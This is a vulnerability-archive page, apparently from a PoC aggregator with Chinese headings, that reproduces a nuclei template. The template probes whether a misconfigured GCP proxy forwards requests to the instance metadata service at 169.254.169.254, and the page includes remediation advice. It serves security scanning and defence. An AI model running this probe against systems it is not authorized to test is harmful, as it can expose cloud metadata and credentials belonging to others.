---
title: 'metadata-service-gcp: Google GCP Metadata Service Check'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Google GCP Metadata Service
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/proxy/metadata-google.yaml
biupoc_url: https://poc.biu.life/ti/vmcZlLtRiKv__TXu5lZZNVc0acKv9zVPRbd1r6RNknqZ-00gEX8o8Pt40HcufkvUko9QMnoiQ_9bhns9huptYSlBjqQ3kA
references:
- https://github.com/projectdiscovery/nuclei-templates
- https://docs.cloud.google.com/compute/docs/metadata/overview
- https://docs.cloud.google.com/compute/docs/metadata/querying-metadata
- https://hackingthe.cloud/gcp/general-knowledge/metadata_in_google_cloud_instances/
- https://github.com/googleapis/gcp-metadata
- https://medium.com/@jaredhatfield/exploring-the-quirks-of-gcps-metadata-server-c69903632edb
- https://coroot.com/blog/cloud-metadata/
- https://github.com/projectdiscovery/nuclei-templates/issues/13698
---

# metadata-service-gcp: Google GCP Metadata Service Check

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vmcZlLtRiKv__TXu5lZZNVc0acKv9zVPRbd1r6RNknqZ-00gEX8o8Pt40HcufkvUko9QMnoiQ_9bhns9huptYSlBjqQ3kA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Google GCP Metadata Service
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Google cloud (GCP) host is configured as a proxy which allows access to the instance metadata service. This could allow significant access to the host/infrastructure.

## PoC

```yaml
id: metadata-service-gcp

# This attack abuses a misconfigured proxy that allows access to the metadata
# IP or a name which resolves to the IP. A standard proxy request is made to
# the proxy using the full metadata URL, which the proxy will fulfill to its
# own metadata service.
#
# The proxy may also be vulnerable to host/port enumeration on localhost or
# inside the private network.
info:
  name: Google GCP Metadata Service Check
  author: sullo
  severity: critical
  description: The Google cloud (GCP) host is configured as a proxy which allows access to the instance metadata service. This could allow significant access to the host/infrastructure.
  remediation: Disable the proxy or restrict configuration to only allow access to approved hosts/ports. Upgrade to IMDSv2 if possible.
  reference:
    - https://cloud.google.com/compute/docs/metadata/default-metadata-values
    - https://blog.projectdiscovery.io/abusing-reverse-proxies-metadata/
    - https://www.mcafee.com/blogs/enterprise/cloud-security/how-an-attacker-could-use-instance-metadata-to-breach-your-app-in-aws/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N
    cvss-score: 9.3
    cwe-id: CWE-441
  metadata:
    max-request: 2
  tags: exposure,config,google,gcp,proxy,misconfig,metadata,vuln

http:
  - raw:
      - |+
        GET http://{{hostval}}/computeMetadata/v1/project/ HTTP/1.1
        Host: {{hostval}}
        Metadata-Flavor: Google

    payloads:
      hostval:
        - aws.oast.online
        - 169.254.169.254
    unsafe: true
    matchers:
      - type: word
        part: body
        words:
          - "attributes/"
# digest: 490a0046304402207f1d30a601187dc0050ab613be96bdbf82269a70a684899e0f7e34796805ce9d02203d6761dac864716709eb3dbb00c2e4dd5f19c919ecd17328c0d92d295c07db8e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_metadata-service-gcp-google-gcp-metadata-service-check.yaml`](../../pocs/2025/2025_metadata-service-gcp-google-gcp-metadata-service-check.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/proxy/metadata-google.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://docs.cloud.google.com/compute/docs/metadata/overview
- https://docs.cloud.google.com/compute/docs/metadata/querying-metadata
- https://hackingthe.cloud/gcp/general-knowledge/metadata_in_google_cloud_instances/
- https://github.com/googleapis/gcp-metadata
- https://medium.com/@jaredhatfield/exploring-the-quirks-of-gcps-metadata-server-c69903632edb
- https://coroot.com/blog/cloud-metadata/
- https://github.com/projectdiscovery/nuclei-templates/issues/13698
